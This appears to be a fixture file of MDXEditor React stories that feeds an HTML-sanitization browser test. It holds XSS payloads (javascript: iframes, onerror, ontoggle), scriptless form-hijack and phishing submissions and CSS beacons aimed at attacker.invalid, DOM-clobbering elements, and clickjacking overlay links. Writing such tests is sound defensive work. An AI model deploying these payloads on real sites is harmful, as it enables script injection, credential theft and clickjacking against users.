import React from 'react'
import { MDXEditor, MDXEditorMethods, imagePlugin, linkPlugin, tablePlugin } from '../'
import uiStyles from '../styles/ui.module.css'

// Each payload sets a window flag if it runs; tests/browser/html-sanitization.spec.ts asserts that none is set.
const untrustedHtml = `
<iframe src="javascript:parent.__xss_iframe_js=1"></iframe>

<iframe srcdoc="<img src=x onerror=parent.__xss_srcdoc=1>"></iframe>

<object data="javascript:parent.__xss_object=1"></object>

<div onmouseover="window.__xss_hover=1" style="width:100%;height:200px">hover target</div>

<details open ontoggle="window.__xss_toggle=1">details</details>

<form action="javascript:window.__xss_form=1"><button>submit</button></form>

| cell |
| --- |
| <details open ontoggle="window.__xss_table=1">nested</details> |
`

export function UntrustedHtml() {
  return <MDXEditor markdown={untrustedHtml} plugins={[tablePlugin()]} />
}

export function SuppressedHtmlImage() {
  return <MDXEditor markdown={`<img src="x" onerror="window.__xss_img=1">`} plugins={[imagePlugin()]} suppressHtmlProcessing />
}

export function ExportedImage() {
  const ref = React.useRef<MDXEditorMethods>(null)
  const [markdown, setMarkdown] = React.useState('')
  return (
    <>
      <MDXEditor ref={ref} markdown={`<img src="x" srcset="x" onerror="window.__xss_img_export=1" />`} plugins={[imagePlugin()]} />
      <button
        onClick={() => {
          setMarkdown(ref.current?.getMarkdown() ?? '')
        }}
      >
        Export markdown
      </button>
      <pre aria-label="Exported markdown">{markdown}</pre>
    </>
  )
}

export function AllowedIframe() {
  return (
    <MDXEditor
      markdown={`
<iframe src="https://example.invalid/embed" title="allowed embed"></iframe>

<iframe src="javascript:parent.__xss_iframe_js=1" title="javascript embed"></iframe>

<iframe srcdoc="<img src=x onerror=parent.__xss_srcdoc=1>" title="srcdoc embed"></iframe>

| cell |
| --- |
| <iframe src="https://example.invalid/cell" title="cell embed"></iframe> |
`}
      plugins={[tablePlugin()]}
      allowedUnsafeHtmlTags={['iframe']}
    />
  )
}

const overlay = 'position:fixed;top:0;left:0;width:100vw;height:100vh;opacity:0.01;z-index:2147483647'

// Scriptless payloads: each one tries to use the host page (its form, its ids, the viewer's network)
// without running script. tests/browser/html-sanitization.spec.ts asserts that none of them works.
const hostPageAttacks = `
visible text

<input type="hidden" name="role" value="admin" />

<button formaction="https://attacker.invalid/steal" style="${overlay}">inside</button>

<button form="hostForm" formaction="https://attacker.invalid/steal-by-id" style="${overlay}">by id</button>

<form action="https://attacker.invalid/phish" method="post"><input name="password" value="secret" /><button style="${overlay}">phish</button></form>

<div style="background:url(https://attacker.invalid/beacon-div)">beacon</div>

text <span style="background-image:url(https://attacker.invalid/beacon-span)">beacon span</span>

<form name="getElementById"></form>

<div id="hostSave">shadow</div>

| cell |
| --- |
| <button form="hostForm" formaction="https://attacker.invalid/steal-from-cell" style="${overlay}">in table cell</button> |
`

export function HostPageAttacks() {
  return (
    <form id="hostForm" action="/host-save" method="post">
      <input type="hidden" name="csrf" value="host-token" />
      <MDXEditor markdown={hostPageAttacks} plugins={[tablePlugin()]} />
      <button type="submit" id="hostSave">
        Host save
      </button>
    </form>
  )
}

// In read-only mode a click on a link navigates, so a link that covers the page takes every click.
const readOnlyOverlays = `
visible text

<a href="https://attacker.invalid/nav-style" style="${overlay}">style</a>

<a href="https://attacker.invalid/nav-class" class="${uiStyles.dialogOverlay}" style="background-color:transparent">class</a>

<a href="https://attacker.invalid/nav-class-case" class="${uiStyles.dialogOverlay.toUpperCase()}" style="background-color:transparent">class in another case</a>

<dialog open style="width:100vw;height:100vh;margin:-2000px;padding:2000px"><a href="https://attacker.invalid/nav-dialog" style="display:block;height:100vh">dialog</a></dialog>

<a href="https://attacker.invalid/nav-margin" style="display:block;margin:-2000px;padding:2000px">margin</a>
`

export function ReadOnlyOverlays() {
  return (
    <>
      <p style={{ padding: 40 }}>host content</p>
      <MDXEditor markdown={readOnlyOverlays} readOnly />
    </>
  )
}

const pixel = 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'

// The image plugin renders its own `<img>`, so the overlays above do not cover it.
const readOnlyImageOverlay = `
visible text

text <a href="https://attacker.invalid/nav-image"><img src="${pixel}" alt="overlay image" class="author-class ${uiStyles.dialogOverlay}" width="4000" height="4000" /></a>
`

export function ReadOnlyImageOverlay() {
  return (
    <>
      <p style={{ padding: 40 }}>host content</p>
      <MDXEditor markdown={readOnlyImageOverlay} readOnly plugins={[linkPlugin(), imagePlugin()]} />
    </>
  )
}

export function PasteTarget() {
  return (
    <>
      <form id="hostForm" action="/host-save" method="post">
        <input type="hidden" name="csrf" value="host-token" />
      </form>
      <MDXEditor markdown="paste here" />
    </>
  )
}
